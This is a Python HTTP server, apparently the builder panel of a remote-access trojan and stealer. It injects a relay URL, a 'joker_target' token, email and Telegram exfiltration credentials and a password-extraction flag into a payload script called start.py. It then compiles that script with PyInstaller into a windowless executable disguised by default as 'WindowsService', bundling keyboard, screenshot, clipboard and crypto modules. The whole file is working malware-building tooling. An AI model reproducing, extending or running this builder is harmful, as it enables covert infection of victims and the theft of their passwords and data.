#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
Builder Server v2.0 — API completa para build via frontend (dashboard).
Porta padrão: 7799
"""
import http.server
import json
import os
import re
import sys
import subprocess
import base64
import shutil
import tempfile
import threading
import time
from datetime import datetime
from urllib.parse import urlparse, unquote

# ---------------------------------------------------------------------------
# Config
# ---------------------------------------------------------------------------
BUILDER_PORT = 7799
BUILDER_HOST = "0.0.0.0"
PROJECT_DIR = os.path.dirname(os.path.abspath(__file__))
DIST_DIR = os.path.join(PROJECT_DIR, "dist")
BUILD_DIR = os.path.join(PROJECT_DIR, "build")
ICONS_DIR = os.path.join(PROJECT_DIR, "icons")
OUTPUT_DIR = os.path.join(PROJECT_DIR, "builder_output")
SOURCE_FILE = os.path.join(PROJECT_DIR, "start.py")

build_status = {
    "running": False,
    "progress": 0,
    "stage": "idle",
    "message": "",
    "last_build": None,
    "last_exe_path": None,
    "last_exe_name": None,
    "last_exe_size": None,
    "error": None,
    "log_tail": [],
}

_status_lock = threading.Lock()


def ensure_dirs():
    for d in (DIST_DIR, BUILD_DIR, ICONS_DIR, OUTPUT_DIR):
        os.makedirs(d, exist_ok=True)


def _set_status(**kwargs):
    with _status_lock:
        build_status.update(kwargs)
        if "message" in kwargs and kwargs["message"]:
            tail = list(build_status.get("log_tail") or [])
            tail.append(str(kwargs["message"])[:300])
            build_status["log_tail"] = tail[-40:]


def _sanitize_exe_name(name):
    name = (name or "WindowsService").strip()
    name = re.sub(r"[^\w\-. ]+", "", name, flags=re.UNICODE)
    name = name.replace(" ", "_")
    if name.lower().endswith(".exe"):
        name = name[:-4]
    if not name:
        name = "WindowsService"
    return name[:64]


def _normalize_relay(relay):
    """Aceita host:port, ws://host:port, wss://host:port → ws://host:port"""
    relay = (relay or "").strip()
    if not relay:
        return "ws://127.0.0.1:8765"
    if relay.startswith("ws://") or relay.startswith("wss://"):
        return relay
    return "ws://" + relay.lstrip("/")


def _replace_assignment(source, var_name, value, is_bool=False, is_int=False):
    """Substitui VAR = ... no source Python de forma segura."""
    if is_bool:
        lit = "True" if value else "False"
        pattern = rf'^({re.escape(var_name)}\s*=\s*)(True|False)(\s*(?:#.*)?)?$'
        repl = rf'\g<1>{lit}\g<3>'
    elif is_int:
        lit = str(int(value))
        pattern = rf'^({re.escape(var_name)}\s*=\s*)(\d+)(\s*(?:#.*)?)?$'
        repl = rf'\g<1>{lit}\g<3>'
    else:
        # string
        escaped = str(value).replace("\\", "\\\\").replace('"', '\\"')
        lit = f'"{escaped}"'
        pattern = rf'^({re.escape(var_name)}\s*=\s*)(["\']).*?\2(\s*(?:#.*)?)?$'
        repl = rf'\g<1>{lit}\g<3>'

    new_source, n = re.subn(pattern, repl, source, count=1, flags=re.MULTILINE)
    return new_source if n else source


def modify_source(config):
    """Injeta configurações do builder no start.py."""
    with open(SOURCE_FILE, "r", encoding="utf-8") as f:
        source = f.read()

    relay = _normalize_relay(config.get("relay_url", ""))
    target_token = config.get("target_token") or "joker_target_2025"

    # relay_url = "ws://..."
    source = re.sub(
        r'relay_url\s*=\s*["\'][^"\']*["\']',
        f'relay_url = "{relay}"',
        source,
        count=1,
    )

    # token de auth do target no websocket (linha "token": "...")
    source, ntok = re.subn(
        r'("token"\s*:\s*)(["\'])([^"\']*)\2',
        rf'\1\2{target_token}\2',
        source,
        count=1,
    )
    if ntok == 0:
        # fallback explícito joker_target_*
        source = source.replace("joker_target_2025", target_token)

    # Flags / credenciais
    if "email_enabled" in config:
        source = _replace_assignment(source, "EMAIL_ENABLED", bool(config["email_enabled"]), is_bool=True)
    if config.get("email_from"):
        source = _replace_assignment(source, "EMAIL_FROM", config["email_from"])
    if config.get("email_password"):
        source = _replace_assignment(source, "EMAIL_PASSWORD", config["email_password"])
    if config.get("email_to"):
        source = _replace_assignment(source, "EMAIL_TO", config["email_to"])
    if config.get("telegram_token"):
        source = _replace_assignment(source, "TELEGRAM_TOKEN", config["telegram_token"])
    if config.get("telegram_chat_id"):
        source = _replace_assignment(source, "TELEGRAM_CHAT_ID", config["telegram_chat_id"])
    if "extract_passwords" in config:
        source = _replace_assignment(source, "EXTRACT_PASSWORDS", bool(config["extract_passwords"]), is_bool=True)

    return source


def _generate_spec_file(temp_dir, temp_source, exe_name, icon_path, use_upx):
    icon_line = f"icon=r'{icon_path}'," if icon_path and os.path.exists(icon_path) else ""
    upx_line = "True" if use_upx else "False"
    proj = PROJECT_DIR.replace("\\", "\\\\")
    src = temp_source.replace("\\", "\\\\")

    spec_content = f'''# -*- mode: python ; coding: utf-8 -*-
# Auto-generated by Builder Server v2.0
from PyInstaller.utils.hooks import collect_all, collect_submodules

req_datas, req_binaries, req_hiddenimports = collect_all('requests')
urllib3_datas, urllib3_binaries, urllib3_hiddenimports = collect_all('urllib3')
certifi_datas, certifi_binaries, certifi_hiddenimports = collect_all('certifi')
charset_datas, charset_binaries, charset_hiddenimports = collect_all('charset_normalizer')
idna_datas, idna_binaries, idna_hiddenimports = collect_all('idna')
ws_datas, ws_binaries, ws_hiddenimports = collect_all('websockets')
crypto_datas, crypto_binaries, crypto_hiddenimports = collect_all('Cryptodome')
kb_datas, kb_binaries, kb_hiddenimports = collect_all('keyboard')
pil_datas, pil_binaries, pil_hiddenimports = collect_all('PIL')
mss_datas, mss_binaries, mss_hiddenimports = collect_all('mss')
psutil_datas, psutil_binaries, psutil_hiddenimports = collect_all('psutil')

all_datas = (req_datas + urllib3_datas + certifi_datas + charset_datas +
    idna_datas + ws_datas + crypto_datas + kb_datas + pil_datas + mss_datas + psutil_datas)
all_binaries = (req_binaries + urllib3_binaries + certifi_binaries + charset_binaries +
    idna_binaries + ws_binaries + crypto_binaries + kb_binaries + pil_binaries +
    mss_binaries + psutil_binaries)
all_hiddenimports = (req_hiddenimports + urllib3_hiddenimports + certifi_hiddenimports +
    charset_hiddenimports + idna_hiddenimports + ws_hiddenimports + crypto_hiddenimports +
    kb_hiddenimports + pil_hiddenimports + mss_hiddenimports + psutil_hiddenimports +
    collect_submodules('requests') + collect_submodules('urllib3') +
    collect_submodules('certifi') + collect_submodules('charset_normalizer') +
    collect_submodules('websockets') + collect_submodules('Cryptodome') +
    collect_submodules('keyboard') + collect_submodules('PIL') +
    collect_submodules('mss') + collect_submodules('psutil') +
    ['win32api', 'win32console', 'win32event', 'win32gui', 'win32clipboard',
     'winerror', 'win32con', 'pywintypes', 'win32security', 'win32process', 'win32file',
     'win32service', 'win32serviceutil', 'servicemanager',
     'smtplib', 'email', 'email.mime', 'email.mime.multipart', 'email.mime.text',
     'email.mime.base', 'email.encoders', 'queue', 'ctypes', 'threading', 'json',
     'base64', 'hashlib', 'shutil', 'subprocess', 'zipfile', 'io', 'sqlite3',
     'winreg', 'encodings', 'encodings.utf_8', 'encodings.ascii',
     'encodings.latin_1', 'encodings.cp1252'])

a = Analysis(
    [r'{src}'],
    pathex=[r'{proj}'],
    binaries=all_binaries,
    datas=all_datas,
    hiddenimports=all_hiddenimports,
    hookspath=[],
    hooksconfig={{}},
    runtime_hooks=[],
    excludes=[],
    noarchive=False,
    optimize=0,
)
pyz = PYZ(a.pure)
exe = EXE(
    pyz,
    a.scripts,
    a.binaries,
    a.datas,
    [],
    name='{exe_name}',
    debug=False,
    bootloader_ignore_signals=False,
    strip=False,
    upx={upx_line},
    upx_exclude=[],
    runtime_tmpdir=None,
    console=False,
    disable_windowed_traceback=False,
    argv_emulation=False,
    target_arch=None,
    codesign_identity=None,
    entitlements_file=None,
    {icon_line}
)
'''
    spec_path = os.path.join(temp_dir, f"{exe_name}.spec")
    with open(spec_path, "w", encoding="utf-8") as f:
        f.write(spec_content)
    return spec_path


def _save_icon_from_config(config, temp_dir):
    """Salva ícone de base64 ou path existente. Retorna caminho ou ''."""
    b64 = config.get("icon_base64") or ""
    if b64:
        # data:image/png;base64,... ou raw base64
        if "," in b64:
            header, b64 = b64.split(",", 1)
            ext = ".png"
            if "icon" in header:
                ext = ".ico"
            elif "jpeg" in header or "jpg" in header:
                ext = ".jpg"
        else:
            ext = ".png"
        try:
            raw = base64.b64decode(b64)
            path = os.path.join(temp_dir, "icon" + ext)
            with open(path, "wb") as f:
                f.write(raw)
            # Copia também para icons/
            dest = os.path.join(ICONS_DIR, f"build_icon_{int(time.time())}{ext}")
            shutil.copy2(path, dest)
            return path
        except Exception as e:
            _set_status(message=f"Aviso: ícone inválido ({e})")
            return ""

    icon_path = config.get("icon_path") or ""
    if icon_path and os.path.exists(icon_path):
        return icon_path
    return ""


def run_build(config):
    if build_status.get("running"):
        return

    _set_status(
        running=True,
        progress=5,
        stage="preparing",
        message="Preparando build...",
        error=None,
        last_exe_path=None,
        last_exe_name=None,
        last_exe_size=None,
        log_tail=[],
    )

    temp_dir = tempfile.mkdtemp(prefix="builder_")
    try:
        if not os.path.exists(SOURCE_FILE):
            raise FileNotFoundError(f"start.py não encontrado: {SOURCE_FILE}")

        _set_status(progress=10, message="Injetando configurações no source...")
        modified = modify_source(config)
        temp_source = os.path.join(temp_dir, "start.py")
        with open(temp_source, "w", encoding="utf-8") as f:
            f.write(modified)

        exe_name = _sanitize_exe_name(config.get("exe_name", "WindowsService"))
        use_upx = bool(config.get("use_upx", False))
        icon_path = _save_icon_from_config(config, temp_dir)

        _set_status(progress=20, stage="spec", message="Gerando arquivo .spec...")
        spec_path = _generate_spec_file(temp_dir, temp_source, exe_name, icon_path, use_upx)

        python_exe = sys.executable
        venv_py = os.path.join(PROJECT_DIR, ".venv", "Scripts", "python.exe")
        if os.path.exists(venv_py):
            python_exe = venv_py

        # Garante PyInstaller
        _set_status(progress=25, stage="compile", message="Iniciando PyInstaller...")
        workpath = os.path.join(temp_dir, "build")
        cmd = [
            python_exe, "-m", "PyInstaller",
            "--clean",
            "--noconfirm",
            f"--distpath={DIST_DIR}",
            f"--workpath={workpath}",
            spec_path,
        ]

        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            cwd=PROJECT_DIR,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )

        progress = 30
        for line in process.stdout:
            line = (line or "").rstrip()
            if not line:
                continue
            # progress heuristics
            low = line.lower()
            if "analyzing" in low:
                progress = max(progress, 40)
            elif "processing" in low or "checking" in low:
                progress = max(progress, 55)
            elif "building pyz" in low or "building pkg" in low:
                progress = max(progress, 70)
            elif "building exe" in low:
                progress = max(progress, 85)
            elif "completed successfully" in low or "build complete" in low:
                progress = max(progress, 95)
            _set_status(progress=min(progress, 95), message=line[:240])

        process.wait()
        if process.returncode != 0:
            _set_status(
                running=False,
                stage="error",
                progress=0,
                error="Falha no PyInstaller (exit %s)" % process.returncode,
                message="Build falhou. Verifique dependências e start.py.",
            )
            return

        exe_path = os.path.join(DIST_DIR, exe_name + ".exe")
        if not os.path.exists(exe_path):
            # procura qualquer exe recente em dist
            candidates = [
                os.path.join(DIST_DIR, f)
                for f in os.listdir(DIST_DIR)
                if f.lower().endswith(".exe")
            ]
            if candidates:
                exe_path = max(candidates, key=os.path.getmtime)
            else:
                _set_status(
                    running=False,
                    stage="error",
                    progress=0,
                    error="EXE não encontrado em dist/",
                    message="Build terminou sem gerar executável.",
                )
                return

        # Copia para builder_output com timestamp
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        out_name = f"{exe_name}_{stamp}.exe"
        out_path = os.path.join(OUTPUT_DIR, out_name)
        shutil.copy2(exe_path, out_path)
        size = os.path.getsize(exe_path)

        _set_status(
            running=False,
            stage="success",
            progress=100,
            message="Build concluído com sucesso!",
            last_build=datetime.now().isoformat(timespec="seconds"),
            last_exe_path=exe_path,
            last_exe_name=os.path.basename(exe_path),
            last_exe_size=size,
            error=None,
        )
    except Exception as e:
        _set_status(
            running=False,
            stage="error",
            progress=0,
            error=str(e),
            message=f"Erro: {e}",
        )
    finally:
        shutil.rmtree(temp_dir, ignore_errors=True)


class BuilderHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        # silencia access log ruidoso
        pass

    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def _send_json(self, data, status=200):
        body = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self._cors()
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.end_headers()

    def do_GET(self):
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"

        if path in ("/ping", "/"):
            self._send_json({
                "status": "ok",
                "service": "builder",
                "version": "2.0",
                "source_exists": os.path.exists(SOURCE_FILE),
            })
            return

        if path == "/status":
            with _status_lock:
                snap = dict(build_status)
            self._send_json(snap)
            return

        if path == "/download":
            with _status_lock:
                exe_path = build_status.get("last_exe_path")
                exe_name = build_status.get("last_exe_name") or "build.exe"
            if not exe_path or not os.path.exists(exe_path):
                self._send_json({"error": "Nenhum executável disponível"}, 404)
                return
            try:
                with open(exe_path, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header(
                    "Content-Disposition",
                    f'attachment; filename="{exe_name}"',
                )
                self.send_header("Content-Length", str(len(data)))
                self._cors()
                self.end_headers()
                self.wfile.write(data)
            except Exception as e:
                self._send_json({"error": str(e)}, 500)
            return

        self._send_json({"error": "Not found"}, 404)

    def do_POST(self):
        parsed = urlparse(self.path)
        path = parsed.path.rstrip("/") or "/"
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b"{}"
        try:
            config = json.loads(raw.decode("utf-8") or "{}")
        except Exception:
            self._send_json({"success": False, "error": "JSON inválido"}, 400)
            return

        if path == "/build":
            if build_status.get("running"):
                self._send_json({
                    "success": False,
                    "error": "Já existe um build em andamento",
                }, 409)
                return
            if not os.path.exists(SOURCE_FILE):
                self._send_json({
                    "success": False,
                    "error": "start.py não encontrado no servidor builder",
                }, 500)
                return
            threading.Thread(target=run_build, args=(config,), daemon=True).start()
            self._send_json({"success": True, "message": "Build iniciado"})
            return

        self._send_json({"error": "Not found"}, 404)


def main():
    ensure_dirs()
    print("=" * 50)
    print("  Builder Server v2.0")
    print(f"  http://{BUILDER_HOST}:{BUILDER_PORT}")
    print(f"  Source: {SOURCE_FILE}")
    print(f"  Dist:   {DIST_DIR}")
    print("=" * 50)
    http.server.ThreadingHTTPServer(
        (BUILDER_HOST, BUILDER_PORT), BuilderHandler
    ).serve_forever()


if __name__ == "__main__":
    main()
